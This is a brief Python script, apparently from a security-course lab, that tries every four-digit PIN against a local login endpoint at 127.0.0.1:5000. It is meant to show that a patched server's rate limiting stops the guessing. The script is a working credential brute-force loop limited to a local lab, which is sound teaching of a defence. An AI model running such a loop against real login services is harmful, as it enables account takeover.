"""Lab 2.9 — guess every PIN against YOUR local lab and report what happened.
Usage: python brute.py   (with vulnerable.py or patched.py running on 127.0.0.1:5000)"""
import urllib.error, urllib.parse, urllib.request

URL = "http://127.0.0.1:5000/pin-login"
assert URL.startswith("http://127.0.0.1"), "local lab only"


def try_pin(pin):
    data = urllib.parse.urlencode({"user": "alex", "pin": pin}).encode()
    try:
        return urllib.request.urlopen(URL, data, timeout=2).status
    except urllib.error.HTTPError as e:
        return e.code


if __name__ == "__main__":
    for n in range(10000):
        pin = f"{n:04d}"
        code = try_pin(pin)
        if code == 200:
            print(f"found PIN {pin} after {n + 1} tries"); break
        if code == 429:
            print(f"rate limited after {n + 1} tries. The fix works."); break
